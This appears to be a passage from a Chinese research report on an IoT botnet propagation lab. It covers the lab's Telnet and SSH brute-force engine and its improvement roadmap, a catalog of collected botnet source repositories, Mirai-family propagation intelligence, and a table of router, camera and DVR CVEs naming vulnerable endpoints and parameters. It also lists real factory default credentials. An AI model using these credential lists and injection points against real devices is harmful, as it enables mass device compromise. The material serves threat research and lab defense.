| 代表性条目（公开出厂默认） | Telnet：`root/xc3511`(ZTE)、`root/vizxv`(摄像头/DVR)、`root/admin`、`admin/admin`、`root/root`、`root/888888`、`root/hi3518`、`root/ipcam_rt5350`、`admin/admin1234`(Hikvision)、`root/Zte521`、`root/juantech`、`root/anko`、`root/klv123`；SSH：`root/root`、`admin/admin`、`ubnt/ubnt`、`pi/raspberry`、`admin/admin1234`；HTTP：`admin/admin`、`admin/password`、`cisco/cisco`、`telecomadmin/nE7jA%5m`(Huawei)、`admin/888888`；FTP：`anonymous/anonymous`、`admin/admin` 等 |

**worker 的加载与使用（[`cmd/propagator-worker/main.go:108-124`](../cmd/propagator-worker/main.go#L108)）**：

- `-cred-pack` 默认 **false**；启用时对 `["ssh","telnet"]` 循环 `EntriesForService`，共加载 **16+26=42 条**，每条 `Profile="builtin-credpack"`、`ID="builtin:"+id`；HTTP/FTP 的 26 条**不会**进入 propagation job。
- 合并后的 42 条 credential 对**所有目标**使用：目标为 SSH 时先试 16 条 SSH 再试 26 条 Telnet 条目；目标为 Telnet 时同样先试 16 条 SSH 条目。`Engine.Attempt` 按目标端口/协议选择 connector，但**不会按服务过滤 credential 列表**——这是一个可直接修复的缺口（见路线图 P1）。
- `EntriesForService` 按 weight 降序、再 ID 排序；worker 保留顺序，试图体现“高权重优先”，但跨服务混排破坏了优先级。

**Telnet connector（[`telnet.go`](../internal/propagation/telnet.go)）**

- 默认超时 5s；TCP dial；处理 Telnet IAC：对 `DO/WILL ECHO`、`DO/WILL SGA` 应答 WILL/DO，其余 WONT/DONT；剥离 `SB...SE` 子协商；读缓冲上限 8192 字节（登录阶段）。
- 支持 `login:`/`username:`/`user name:`/`user:` 与 `password:`/`passwd:` 提示；若无用户名提示而直接要密码，会先发用户名再发密码；仅在观察到 shell 提示（`# `、`$ `、`> `、`~ #`/`~ $`、`/ #`/`/ $` 等）后视为成功；检测 `incorrect`/`authentication failed`/`access denied`/`invalid password`/`login failed`。
- `Run`：追加随机 `printf '%s%s\n' '<marker>' "$?"` 捕获退出码；输出上限 1 MiB；命令超时默认 5s（调用方可传）；并发同一 Executor 用 mutex 串行。
- `Upload`：把数据 base64 后拼进 `printf '%s' '...' | base64 -d > path && chmod ...`，**上限 4 MiB**；不适合大载荷，需下载器步骤。
- 无 Telnet 选项的完整厂商交互（`enable`/`system`/`sh` 提权命令）——它依赖提示已经是 shell；很多 Mirai 目标需要先发 `enable`/`system`/`sh`，当前 connector 不覆盖。

**SSH connector（[`ssh.go`](../internal/propagation/ssh.go)）**

- 仅密码认证（`ssh.Password`），无密钥/键盘交互；默认 5s；`ClientVersion="SSH-2.0-AtomicLab"`。
- TOFU 主机密钥存储 `TOFUStore` 为**内存 map**，首次见到即信任、之后变更返回 `ErrHostKeyMismatch`；进程重启丢信任，不是持久 known_hosts。
- `Run`：每命令新 session，合并 stdout+stderr，**输出上限 1 MiB**；`ExitError` 返回退出码；超时/ctx 取消关闭 session。
- `Upload`：数据经 stdin 传给 `base64 -d > path`，再 `chmod`；**上限 64 MiB**；远端路径必须 `/`、`./` 或 `~/` 开头；流式 base64 避免命令行长度限制。
- 不解析登录后 banner/锁定提示，SSH 库常把锁定折叠成通用 `unable to authenticate`（engine 注释也承认）。

**并发、退避、锁定规避（[`engine.go`](../internal/propagation/engine.go)、[`credentials.go`](../internal/propagation/credentials.go)、[`job.go`](../internal/propagation/job.go)）**

| 能力 | 实际实现 | 默认/限制 |
|---|---|---|
| 并发 | `RunJob` 用带缓冲 jobs chan + 固定 worker 池；每个 target 一个 worker 完整跑凭据序列/投递 | `spec.Concurrency<=0` → 4；上限为 target 数（无显式全局硬上限，但 ExpandTargets 最多 4096 targets）；worker `-concurrency` 可覆盖 job；exploit 枚举并发默认 8 |
| 同目标多凭据 | per-target 串行（一个 worker 内顺序尝试） | 无并行爆破；每个 worker 同一时间只打一个目标 |
| 尝试次数 | `MaxAttemptsPerTarget`；0=不限 | worker `-cred-max-attempts` 默认 0（不限）；job 可覆盖 |
| 固定间隔 | `PerTargetDelayMs` 加在每次重试前 | 默认 0 |
| 指数退避 | `BackoffBaseMs` 起，按连续失败次数翻倍，封顶 `BackoffMaxMs`；`BackoffMaxMs=0` 不增长；与固定间隔相加 | 默认 0；延迟每步上限 5 分钟；无 jitter |
| 锁定冷却 | 仅当 `LockoutCooldownSec>0`：对错误文本匹配 `locked out`/`account locked`/`too many failed`/`too many login`/`too many attempts`/`rate limit`/`try again later`/`temporarily blocked` 等；命中则中止该目标并记录 engine 级 cooldown，同目标后续直接跳过 | 默认 0（关闭）；冷却上限 24h；只是“检测到后冷却”，不是主动规避；Telnet 解析可能只留下泛化认证错误，SSH 往往被库归一化，因此 best-effort |
| 未知错误 | `MaxUnknownErrors`：0=首次未知错误即停；>0 时累计到阈值才跳目标 | 默认 0 |
| 传输/范围错误 | 立即结束该目标（不浪费凭据） | 已有 |
| 并发攻击/资源 | 没有每目标并发锁/全局速率上限；引擎冷却 map 在 job 间共享于同一 Engine | 需要 job 级/部署级配置来限速 |

**实践含义**：默认 `-cred-pack` + 默认策略会在单目标上最多尝试 42 次且没有延迟/退避/锁定冷却；在真实设备上容易触发锁定或封禁。实验室应显式设置 `-cred-max-attempts`、`-cred-delay-ms`、`-cred-backoff-*`、`-cred-lockout-sec`，并修正按协议过滤 credential 的问题。

### 2.5 `internal/botnet/catalog.json` 的 122 条是什么

- 它是 `internal/botnet` 用 `//go:embed` 嵌入的**元数据目录**，每条对应下载器目录里的一个公开 GitHub 仓库（`repo/category/status/branch/archive_bytes/files/extracted_bytes/notes/local_source_path/success`）。[`catalog.go`](../internal/botnet/catalog.go) 明确声明：**只嵌入紧凑元数据，不读取、不构建、不导入、不执行收集到的源码**；家族画像 `families.go` 是静态研究分类，`RuntimeVerified=false`。它不是 122 个已接入的可运行插件。
- 统计（从 [`catalog.json`](../internal/botnet/catalog.json) 计算）：**122 条**，状态 **downloaded 120**、**too_large 1**（`illusionsec/DDOS-archive`）、**not_found 1**（`0x4meliorate/toxnet`）；总归档约 1.467 GB、解压约 2.465 GB、89,561 文件。该目录是“下载器目录分类”，不等同于质量/许可/成熟度。
- 按 category：

| category | 条数 | downloaded | 与 IoT/Mirai 的关系 |
|---|---:|---:|---|
| `c2-frameworks` | 28 | 27 | 含 `nyzxor/AXIS-Mirai`（AXIS-Mirai/C2，IoT bot 源码）、`aaron-hobdy/kaiten`（Tsunami/Kaiten 源码线索）、`vmeono/botnet-IRC`、`hoangtuvungcao/hydra_botnet_p2p` 等；也混有通用 C2/ToxNet。 |
| `ddos-tools` | 24 | 24 | DDoS 工具/放大工具，和传播无直接关系；Mirai 的 DDoS 模块可作为对照。 |
| `loaders-evasion` | 21 | 21 | ELF loader/加壳/内存执行/持久化；含 `adamhlt/TL-WR841N`（路由器固件/加载器相关，名称指示）。 |
| `iot-botnets` | **21** | **20**（1 too_large） | 核心 IoT 目录：Mirai 源码/镜像/变种、Atomic-Mirai/Condi-Mirai、SX-C2、TL-BOTS、`ifding/iot-malware`（Bashlite/Lizkebab 合集）、`kn0wl3dge/mozitools`（仅 Mozi 分析/解包工具）、研究/IOC 资料（`Hariru0x00/IoT-Botnet-Analysis`、`deepfield/public-research`、`xuguowong/Mirai-MAL`）。不是 21 个都能编译运行。 |
| `ecosystem-extras` | 16 | 16 | 含 `Egida/Atomic-Mirai`、`nyzxor/Reaper-C2`（自述 Atomic-Mirai fork）、ToxNet 等；部分是通用 C2/对照。 |
| `vuln-pocs` | 12 | 12 | 通用漏洞 PoC/扫描器；IoT 直接相关：`netsecfish/tbk_dvr_command_injection`（CVE-2024-3721）、`nu113d/CVE-2024-12856`（Four-Faith）、`jokeir07x/CVE-2024-7120-Exploit-by-Dark-07x`（Raisecom）；另有 React2Shell/Cisco ISE/XWiki 等服务器侧 PoC。 |

- 家族画像直接相关：`mirai`（列出 10 个直接仓库 + 3 个相关分析仓库）、`gafgyt-bashlite`（合集内源码）、`qbot`（IoT 的 QBot，不是 Qakbot）、`mozi`（仅 mozitools 分析工具，无完整 Mozi 源码）、`hajime`（无源码，只有参考/分析）、`atomic-mirai`（多个衍生仓库）。**不能把目录里存在某个仓库等同于本仓库具备该家族能力**。
- 本地检出说明：`Y:\do\atomic-lab\botnet-sources\` 当前不存在，`tree.json` 也没有 `botnet-sources/` 条目；本报告统计来自嵌入的 `catalog.json`，未读取/运行这些第三方源码。

---

## 3. 公开 IoT 僵尸网络传播面（威胁情报）

### 3.1 主要家族/变种对比

> 时间/归属按公开报告；“目标架构”仅写报告明确提及或源码可核对的范围，不把“支持多架构”泛化成所有架构。

| 家族/变种 | 首次/关键时间 | C2 与拓扑 | 初始访问/传播 | 目标架构 | 投递/持久化/显著特征 | 来源 |
|---|---|---|---|---|---|---|
| **Mirai**（原始 2016） | 2016-09/10 | 中心 Go CNC；bot 注册 + admin/API；扫描结果经 scanListen 给 loader | **Telnet 默认口令**（62 组加权随机）；SYN 扫 23/2323；不靠 CVE | ARM、ARM7、MIPS/MPSL、PPC、SH4、SPC（样本可见）；源码另有 x86、m68k | loader 探测架构→wget/tftp/echo 下载 multi-arch ELF；DLR 回退；DDoS 10 类；源码泄露后成为变种基座；killer 竞争 | [S1] |
| **Satori** | 2017-12（360 监测）；早期版本先于 12 月 | 去中心化 worm 化：**bot 自身扫描/利用，不再依赖 loader/scanner 分工** | 嵌入 HTTP/SOAP 利用：`37215`（后续确认为 HG532 CVE-2017-17215）与 `52869`（Realtek CVE-2014-8361 派生）；端口按随机数 mod 3 选择 | 样本名覆盖 `mipsel/arm7/x86/x86_64/mips/m68k/arm/sparc/powerpc/superh`，为多架构 Mirai 类 ELF | 感染设备从同一原始 URL 再下载自身→worm 循环；12 小时内 263,250 个 IP 扫 37215、19,403 个扫 52869 | [S3] |
| **Okiru** | 2018-01 | 名称有重叠：360 样本直接叫 `okiru.*`；Check Point 把 HG532 载荷叫 “OKIRU/SATORI” | Satori/Okiru 线依赖 CVE-2017-17215 + Realtek CVE-2014-8361；另有 MalwareMustDie 报告的 **ARC 处理器** Mirai 变种 | 360 样本覆盖 arm/mipsel/mips/x86/x86_64/m68k/sparc/powerpc/superh；ARC 样本是“首个 ARC 恶意软件”报道点 | 与 Satori 同波的变种名/载荷名；不要把“ARC-only”当作全部 Okiru 样本特征 | [S3][S14] |
| **Wicked / Owari**（及 Sora/Omni） | Wicked 2018-05；Owari 同期 | Wicked 是扫描/利用/下载器，下载 `owari.<arch>`；Owari 是 Mirai 变种；Fortinet 认为 Wicked/Sora/Owari/Omni 同一作者生态 | Wicked 原始 SYN 扫 **8080/8443/80/81**：8080 Netgear DGN1000/DGN2200 v1（EDB-43055）；81 CCTV-DVR RCE；8443 Netgear R7000/R6400 CVE-2016-6277；80 调用被入侵 web 服务器上既有 webshell | 多架构 Mirai 类 ELF（按 `owari.{extension}` 下发） | 用“已知 CVE/webshell”替代纯 Telnet 爆破；下载服务器目录后续替换为 Omni，并关联 GPON CVE-2018-10561 | [S6] |
| **Mozi** | 2019-09 发现，2019-12 公开分析 | **P2P/DHT**（扩展 Mainline DHT，ECDSA384 签名配置）；无中心 C2 | 弱 Telnet 口令 + 约 11 类设备漏洞/EXP：Eir D1000 RCI、Vacron NVR、Realtek CVE-2014-8361、Netgear R7000/R6400 cgi-bin、DGN1000 setup.cgi、MVPower/JAWS、Huawei HG532、D-Link HNAP、GPON 10561/10562、D-Link UPnP SOAP TelnetD、CCTV/DVR RCE | 观察样本含 ARM 32-bit uClibc，Unit 42 称 Mozi 针对 MIPS/ARM/x86 | 每个 infected bot 启动本地 HTTP 服务，向新目标提供样本（去 loader 中心化）；进程改名 sshd/dropbear；iptables 开放攻击端口并封 SSH/Telnet 防重复感染；配置同步执行 DDoS/命令/更新 | [S4][S8] |
| **Hajime** | 2016-10 发现 | P2P/DHT，无中心 C2 | 初始仅扫 TCP/23，后用默认口令小字典；扩展扫 **5358** 并加入 ARRIS “password of the day”；使用 Mirai 的 61 条默认口令 + `root/5up`、`Admin/5up` | 多架构 ELF（论文未给完整矩阵） | 与 Mirai 抢设备、以 DHT 维持；没有公开完整源码可核实 | [S9][S11] |
| **Gafgyt / Bashlite**（Lizkebab/Torlus/LizardStresser 等） | 2014 出现；2015 源码公开 | 集中式 IRC 类文本协议/C2 | Telnet 默认口令扫描；变种加入 SSH 爆破、Shellshock 与设备漏洞利用 | 多架构 Linux ELF（ARM/MIPS/x86 等，随构建而变）；同时打 Linux 服务器/路由器 | 模块化 DDoS（SYN/UDP/ICMP/HTTP 等）；源码公开导致大量分支；Mozi 复用了它的单实例/进程改名/ACL 代码 | [S8][S13] |
| **Tsunami / Kaiten** | 2002 起；IoT 时代持续出现（如 2018、2024-2026 SSH 活动） | IRC/中心式 DDoS bot，源码公开后分支多 | 默认口令字典；Telnet；现代活动常针对 **Linux SSH 服务**（弱口令/暴露 SSH） | 多架构 ELF；学术测量中还看到较冷门的 Motorola 68K、SuperH 样本 | DDoS（SYN/PSH-ACK/UDP/HTTP/XMAS 等）；与 Mirai/Gafgyt 并存；不是单一“IoT 专用”家族 | [S12][S13] |
| **BrickerBot** | 2017-04 发现（BrickerBot.1/.2） | 无持久 bot/无 C2；一次性 PDoS 工具 | Telnet 爆破默认口令（如 `root/root`、`root/vizxv` 等） | 与架构无关：登录后直接发 BusyBox/shell 命令 | 不下载二进制；通过覆盖/破坏存储、设备命令使设备“变砖”；Radware 4 天蜜罐记录 1,895 次 PDoS 尝试；是破坏型而非可复用 DDoS 僵尸网络 | [S10] |
| **Nexcorium**（现代 Mirai 变种） | 2026-04 报告 | 中心 C2（域名:端口），watchdog 角色标记 `NXS_WD_CHILD` | **CVE-2024-3721 TBK DVR** 作为初始入口（mdb/mdc 参数）；内嵌 **CVE-2017-17215 HG532** 利用与硬编码 Telnet 口令字典；登录后探测架构 | 下载器按 ARM、MIPS R3000、x86-64（AMD64）投放不同样本 | 复制到 `/usr/local/bin/sysd`；写 `/etc/inittab`、`/etc/rc.local`、`/etc/systemd/system/persist.service`、crontab；自校验 FNV-1a、复制备份、删除原文件；DDoS 含 UDP/ACK/SYN/通用 TCP/SMTP/PSH/URG/UDP blast/VSE 等 | [S7] |
| **Moobot**（补充） | 2021 起 | 集中式 Mirai 变种 | Hikvision CVE-2021-36260；Tenda 路由器已知漏洞；LILIN DVR CVE-2025-34129 被 CNA 点名在野利用 | 多架构 Mirai 类 ELF | 显示“漏洞驱动型”传播；与直接 Telnet 爆破并行 | [S22][S34] |

**传播演化要点（用于实验设计）**

1. **从“扫描→上报→loader 登录→DLR→bot”向“bot 自带 exploit→自下载”演化**：Satori 去掉 loader/scanner 分工，Wicked 直接按端口发不同 exploit，Nexcorium 把 exploit 与口令字典都嵌入 bot。
2. **投递去中心化**：Mozi 让每个失陷节点开本地 HTTP 服务分发样本；传统 loader 仅保留为可选路径。这提高存活率，也让“封印单一 loader 域名”失效。
3. **目标从“所有开放 Telnet 的设备”转向“特定型号/端口”**：8080/8443/CVE-2017-17215(37215)/52869/8080 GPON/81 CCTV/80 DVR 等；端口与设备/漏洞强绑定。
4. **持久化与反再感染**：Mozi 改 iptables 封 Telnet/SSH、进程改名；Nexcorium 用 inittab/rc.local/systemd/cron + 自校验复制；Mirai 原版主要是 watchdog/killer 竞争，不提供通用持久化。
5. **架构扩展**：Mirai 源码已是 9+ 架构；Okiru 证明还会向 ARC 等冷门 IP 扩展；loader 的 AArch64→arm 映射说明“有 ELF 检测”不等于“有正确载荷”。
6. **口令字典与 exploit 混合**：Nexcorium 的报告列出包含大量厂商默认口令的硬编码字典（如 `ubuntu/ubuntu`、`guest/guest`、`support/support`、`admin/admin123`、`root/vizxv` 等类别），并在失败时回退到 Telnet 爆破。

### 3.2 Mirai scanner 的 SYN/ACK 组合与弱口令面

- **探测组合**：raw IPv4/TCP SYN（随机源端口、IP ID 与窗口随机、TTL 64，目标端口 23/2323，约 9:1）→ 读 raw socket 收包，过滤出目的为本机、源端口 23/2323、目的端口等于源端口、`SYN+ACK` 且无 RST/FIN、ack 序号匹配的响应 → 命中后 `connect()` 到相同目标端口 → Telnet IAC 协商 → 尝试加权凭据，最多 10 组 → 成功后通过 TCP 回调 `scanListen` 上报 `ip/port/user/pass`。
- **为什么用 SYN+ACK**：避免对未开放端口建立完整连接；raw 侧只关心端口发现，后续完整 TCP 只对候选目标做。对防御方，过滤入站 23/2323 和出站 48101 回调特征可作为检测点（仅限实验网，勿把 lab 默认 48101 当作真实 IOC）。
- **凭据结构**：Mirai 默认 62 组按权重随机（高权重如 `root/xc3511`、`root/vizxv`、`root/admin`、`admin/admin`、`root/888888`）；没有按厂商指纹选择，也不做用户名/密码分离枚举；因此有效率来自“常见出厂组合命中率”，不是深度爆破。
- **Atomic credpack 对照**：68 条覆盖 Telnet/SSH/HTTP/FTP，条数略多但来源独立，不应与 Mirai 62 条逐项“对账”；worker 当前只用 42 条 SSH/Telnet。

### 3.3 常见 IoT 弱口令/默认凭据类别（防御视角）

| 类别 | 典型设备/界面 | 例子（公开默认值，用于测试集） | 现状/缺口 |
|---|---|---|---|
| ISP CPE / 路由器 Telnet | ZTE、华为 ONT/路由器、D-Link、Netgear、TP-Link 等 | `root/xc3511`、`root/Zte521`、`admin/admin`、`admin/password`、`user/user`、空口令 | Mirai/credpack 均覆盖；真实设备还有 ISP 定制口令，需按型号补充 |
| 摄像头/DVR/NVR Telnet/HTTP | Hikvision、Dahua、HiSilicon/Ralink 方案、Vacron、MVPower 等 | `root/vizxv`、`root/888888`、`root/hi3518`、`root/ipcam_rt5350`、`admin/admin1234`、`admin/12345`、`root/666666`、`root/juantech` | 出厂默认跨设备复用；HTTP 管理页还涉 CSRF/验证码/锁定 |
| 嵌入式 Linux/SSH | 路由器、网关、树莓派、Ubiquiti | `root/root`、`root/toor`、`admin/admin`、`ubnt/ubnt`、`pi/raspberry`、`root/123456` | Atomic SSH 仅密码；没有 `pi` 之外的设备指纹匹配；凭据列表全目标混用 |
| Web 管理页 | 路由器/DVR/NVR/IPCam HTTP/HTTPS | `admin/admin`、`admin/password`、`admin/1234`、`admin/888888`、`cisco/cisco`、`telecomadmin/nE7jA%5m` | **有数据、无 HTTP 登录 connector**；需要表单字段、Cookie、CSRF token、Digest/Basic 支持 |
| FTP/匿名 | 摄像头/DVR/嵌入式 | `anonymous/anonymous`、`admin/admin`、`root/root` | credpack 有 4 条，但无 FTP connector；传播引擎未使用 |
| 其他 | 物联网/工业串口/云 API token | 硬编码厂商密钥、二维码/序列号口令 | 本报告不展开；应纳入资产专项 |

**风险结论**：IoT 入口的第一层仍是“暴露管理面 + 永不修改的出厂默认口令”；第二层是设备 HTTP/SOAP 命令注入。CVE 表里很多“需认证”的漏洞（CVE-2025-29635、CVE-2023-33538、CVE-2024-12856、CVE-2024-7120、AVTECH）在真实传播中常被默认口令/共享口令桥接为低门槛入口；但报告必须区分“CVE 记录的权限向量”与“在野是否实际先拿到口令”。

---

## 4. 主流 IoT/Router/DVR/NVR 漏洞表（主表 26 行、29 个主 CVE 编号；另有 4 个注释交叉引用）

> 选取原则：有公开 PoC/EXP（Exploit-DB、Metasploit、GitHub）或在野僵尸网络利用/持续尝试的代表项；覆盖用户列出的设备类别。**EXP 成熟度**：A=已有公开 EXP 且被在野武器化/大规模尝试；B=公开 PoC/公告可复现（或在野针对同类），但利用条件/成功率受限；C=需认证/配置或主要为认证绕过/辅助入口，不等于一键 RCE。CISA KEV 日期只在有明确来源时写。

| # | CVE / 标识 | 设备与影响范围 | 端口 / 协议 / 入口 | 利用前提（按 CVE/公开 PoC） | EXP 成熟度 / 公开 PoC / 在野 | 来源 |
|---:|---|---|---|---|---|---|
| 1 | **CVE-2017-17215** | Huawei HG532（部分定制固件） | **TCP 37215**，UPnP/TR-064 类 SOAP（HTTP 风格 POST）到 `/ctrlt/DeviceUpgrade_1`，`NewStatusURL`/`NewDownloadURL` 注入 | NVD 写“authenticated attacker”；Check Point/360/Unit 42 在野 Satori/Okiru 报告显示公网 37215 未授权利用；命令注入→下载执行 | **A**。公开 PoC/EDB-43414；Satori/Okiru（2017），Nexcorium（2026）内嵌；`cmd` 通过 shell 元字符 `$()` | [S2][S15][S3][S7] |
| 2 | **CVE-2014-8361** | 使用 Realtek SDK `miniigd` 的路由器/摄像头（多厂商） | **TCP 52869**，UPnP SOAP `NewInternalClient`（可经 HTTP/SOAP） | 未授权；特制 SOAP 命令注入；盲执行，输出不可见 | **A**。公开 Metasploit/Packetstorm 132090、EDB-37169；Satori（2017）/Mozi/Gafgyt；NVD 记录在野至 2023；CISA KEV 2023-09-18 | [S16][S3][S4][S25] |
| 3 | **CVE-2018-10561** / **CVE-2018-10562** | Dasan GPON 家用路由器（多 OEM） | HTTP **8080**（管理 Web），`/GponForm/diag_Form?images/` 等；`dest_host` 等参数 | 10561 认证绕过（在 URL 追加 `?images` 等）+ 10562 `diag_Form` 命令注入；未授权组合利用 | **A**。EDB-44576；Satori 后续波、Omni、Mozi 使用；GPON 路由器大规模扫描 | [S17][S4][S6] |
| 4 | **CVE-2024-12847** | Netgear DGN1000 < 1.1.00.48；Wicked 同时把 **DGN2200 v1** 作为 :8080 目标（DGN2200 的独立 CVE 未在本次检索中核实，不能把 2024-12847 直接套到 DGN2200） | HTTP **8080**，`setup.cgi`（认证绕过→root 命令执行；常见 EDB-43055） | 未授权；crafted HTTP 到 `setup.cgi` | **A**。CVSS 9.8；在野至少自 2017（Wicked/Reaper），2025-02-06 Shadowserver 仍观测；Wicked/Mozi/Reaper 使用 | [S6][S26][S4] |
| 5 | **CVE-2016-6277** | Netgear 多型号（R7000/R6400/R8000/R6250 等；CISA 描述“Multiple Routers”） | HTTP **8443**（Wicked 对 R7000/R6400）、`cgi-bin/` 路径/表单；其他暴露端口随型号 | 未授权 web 表单输入直接进命令行；CSRF 类根因（CWE-352）；需目标 web 管理面可达 | **A**。EDB-41598；CISA KEV 2022-03-07；Wicked/Mozi 等 | [S6][S4][S25] |
| 6 | **CVE-2016-20017** | D-Link DSL-2750B < 1.05 | HTTP **80**（管理 Web），`login.cgi` 的 `cli` 参数（EDB-44760） | 未授权远程命令注入；CVSS 9.8；无需凭据 | **A**。CISA KEV 2024-01-08；公开 EDB/Full Disclosure 2016；在野 2016-2022（Omni/Okane/Hakai 等 Mirai 变种） | [S19][S25] |
| 7 | **CVE-2016-20016**（即 **JAWS webserver RCE / MVPower DVR**） | MVPower CCTV DVR：TV-7104HE 1.8.4 115215B9、TV7108HE 等；其他固件 2014-2019 也可能受影响 | HTTP `/shell` URI（常见 80/8080/81 等管理端口，按部署） | 未授权；`/shell` web shell 直接执行 OS 命令（root） | **A**。CVSS 9.8；EDB-41471；Reaper/Mozi/Wicked 类使用；NVD 记录在野 2017-2022；注意它不是单独的第二款设备 | [S18][S4] |
| 8 | **CVE-2025-34036** | TVT 制造的白牌 CCTV/DVR（“Cross Web Server”，很多 OEM 品牌） | HTTP **81 / 82**，`/language/[lang]/index.html`，`lang` 进入 `tar` 解包命令 | 未授权路径命令注入（按公开记录）；具体受影响 OEM/固件范围以公告为准 | **B+**。2025 追溯 CVE；Wicked 在 2018 已把 **:81 CCTV-DVR RCE** 武器化（来源 [S6]），但是否与 Wicked 命中的每个 OEM 完全同一型号未核实 | [S6][S29] |
| 9 | **CVE-2025-34043** | Vacron NVR v1.4 | HTTP（常见 80/443）`board.cgi`（`end` 参数等）；参考旧公开 PoC | 未授权；输入未净化直接进命令 | **A-**。2025 追溯 CVE；旧 Vacron NVR RCE 已被 Mozi 使用（2019）；VulnCheck 2026 报告把该 CVE 关联到 IoT Reaper、Mirai、RondoDox | [S4][S28] |
| 10 | **CVE-2016-15047** | AVTECH IP Camera/NVR/DVR（含 CloudSetup.cgi 的机型；固件范围未由厂商明确） | HTTP `cgi-bin/supervisor/CloudSetup.cgi`，`exefile` 参数 | **需认证**（VulnCheck 4.0 CVSS PR:L）；认证后可 root 命令注入；旧报告称已修复于 2017 初，但大量 EoL 设备仍在 | **B+**。EDB-40500；Trend Micro/SonicWall 记录在野 botnet 攻击；通常是默认/弱口令先登录；不要写成未授权 RCE | [S20] |
| 11 | **CVE-2017-18368**（另注 CVE-2017-6884） | Zyxel P660HN-T1A 路由器 | HTTP **80**（管理 Web）；`ViewLog.asp` 的 `remote_host` 参数 | **18368**：未授权命令注入（CISA KEV 2023-08-07，CVSS 9.8；Unit 42 记录 Mirai 变种针对企业无线演示/显示系统的 Zyxel P660HN RCE）。**6884** 是另一个向量：需认证的 `ping_ip`/nslookup 诊断命令注入；不要混用编号 | **A**（18368）/ **C**（6884）。18368 有公开利用；6884 需认证（或默认 supervisor 口令） | [S36][S37][S47][S25] |
| 12 | **CVE-2025-34037**（另注经典 EDB-24475） | 多款 Linksys E 系列（CVE 记录列出 E4200/E3200/E2100L 等）；经典 E1500/E2500 v1.0.03 见 EDB-24475 | HTTP **8080**，`/tmUnblock.cgi` / `/hndUnblock.cgi`，`ttcp_ip` 参数 | 未授权 OS 命令注入；E1500/E2500 经典漏洞可启动 telnetd/上传后门（2008-2013 年代）；E1500/E2500 是否在 2025 CVE 的完整型号清单中以 CVE 记录为准 | **B**（2025 公开公告/PoC；尚无本次核实的 Mirai 在野归因）/ **A（历史 E1500/E2500）**。用户提到的 E1500/E2500 应引用 EDB-24475，不要伪造 CVE | [S27] EDB-24475 |
| 13 | **CVE-2015-2051** | D-Link DIR-645 Rev. Ax ≤ 1.04b12（HNAP 设备族） | HTTP 80，HNAP/SOAPAction `GetDeviceSettings`； `/HNAP1/` | 未授权命令注入 | **A**。CISA KEV 2022-02-10；EDB-37171 等；FICORA/CAPSAICIN（2024）持续使用；HNAP 还关联 CVE-2019-10891、CVE-2022-37056、CVE-2024-33112 等设备 | [S44][S25] |
| 14 | **CVE-2016-10372** | Eir D1000 调制解调器（TR-064 暴露在 WAN）；同批 CERT-FR 告警覆盖更广 DSL 路由器，不要扩大为所有设备 | **TCP 7547**（TR-069/TR-064 守护进程），SOAP `NewNTPServer` 等 | TR-064 访问控制缺失 + 命令注入/开启 WAN 管理；可能需特定 ISP 配置 | **A-**。Mirai 变种 2016-11 利用；EDB-40740；CERT-FR 2016 告警 | [S42][S43] |
| 15 | **CVE-2023-1389** | TP-Link Archer AX21（AX1800）< 1.1.4 Build 20230219 | HTTP 80/443，`/cgi-bin/luci;stok=/locale` 的 `country` 参数 | 未授权 root 命令注入（CVSS 向量 AV:A，管理面暴露到不可信网络即可触发） | **A**。公开 PoC/Fortinet；Mirai/Moobot/Miori/Gafgyt/AGoent/Condi/Gayfemboy/RondoDox 等 2023-2026 持续使用 | [S30][S33][S32] |
| 16 | **CVE-2023-33538** | TP-Link TL-WR940N v2/v4、TL-WR841N v8/v10、TL-WR740N v1/v2（EoL） | HTTP 80/443，`/userRpm/WlanNetworkRpm.htm` 的 `ssid1` | **需认证**；`ssid1` 进入 `iwconfig ... essid` 命令注入；CISA KEV 2025-06-16 | **B**。KEV 但 Unit 42 2026 分析发现野外样本用错参数（`ssid` 而非 `ssid1`），只证实尝试/失败，未证实大规模成功感染 | [S31][S25] |
| 17 | **CVE-2025-29635** | D-Link DIR-823X 240126 / 240802（EoL） | HTTP 80/443，**POST** `/goform/set_prohibiting`，`macaddr` 等字段 | **需高权限认证**（NVD CVSS 7.2 PR:H）；命令注入；Mirai `tuxnokill` 活动是否总是先使用默认口令未核实 | **A（在野）但需认证**。CISA KEV 2026-04-24；公开 PoC/Akamai 2026-04 报告 Mirai 活动；本仓插件仅候选检测，不尝试口令 | [S40][S25][本仓插件] |
| 18 | **CVE-2024-3721** | TBK DVR-4104 / DVR-4216（固件截至 2024-04-12） | HTTP 80/8080，`/device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___`，`mdb`/`mdc` | CNA CVSS 6.3 PR:L；公开 PoC 使用固定 `Cookie: uid=1`（无密码）；命令注入→下载脚本/多架构 ELF | **A**。公开 PoC `netsecfish/tbk_dvr_command_injection`；RondoDox（2025）、Nexcorium（2026）在野；本仓已有 check-only 指纹插件 | [S7][S32][S41][本仓插件] |
| 19 | **CVE-2018-5767** | Tenda AC15 固件 V15.03.1.16_multi | HTTP 80/443 管理 Web；`Cookie` 头 `password=` 参数 | 未授权栈溢出→RCE；需要绕过 ASLR/NX、适配固件；不同固件布局不同 | **B**。公开 PoC（Fidus）；LevelBlue 观察到 Moobot 扫描 Tenda 已知但少见漏洞，是否专指本 CVE 未确认；不作为“一键通杀” | [S23][S24] |
| 20 | **CVE-2021-36260** | Hikvision 多款摄像头/NVR 的 Web 服务器（受影响型号/固件范围见公告） | HTTP/HTTPS **80/443**，特制请求到 Web 服务器 | 未授权命令注入（输入校验不足）；部分型号需特定请求格式；公开 PoC 成熟 | **A**。CISA KEV 2022-01-10；Fortinet 记录 Moobot 大规模利用；公开 PoC/批量扫描器常见；CVSS 9.8 | [S34][S25][S38] |
| 21 | **CVE-2018-25118** | GeoVision 嵌入式 IP 设备（GV-BX1500/GV-MFD1501 等），EOL | HTTP 80/443，`/PictureCatch.cgi` | 未授权命令注入（VulnCheck 确认）；厂商已 EOL | **A**。公开 EDB-43982（多漏洞合集）；VulnCheck 观察到 2025-10-19 起在野利用；优先 P1 | [S21][S45] |
| 22 | **CVE-2025-34129** | LILIN DVR 固件 < 2.0b60_20200207 | HTTP 配置接口；上传含 FTP/NTP Server 字段的恶意 XML，后续配置同步执行 | **需配置接口访问/认证**（或已接管会话）；shell 命令在同步时以高权限执行 | **A-（在野）但需配置访问**。CVE CNA 明说被 **Moobot** 在野利用；有公开公告/研究；P2 或 P1（取决于认证 connector） | [S22][S34] |
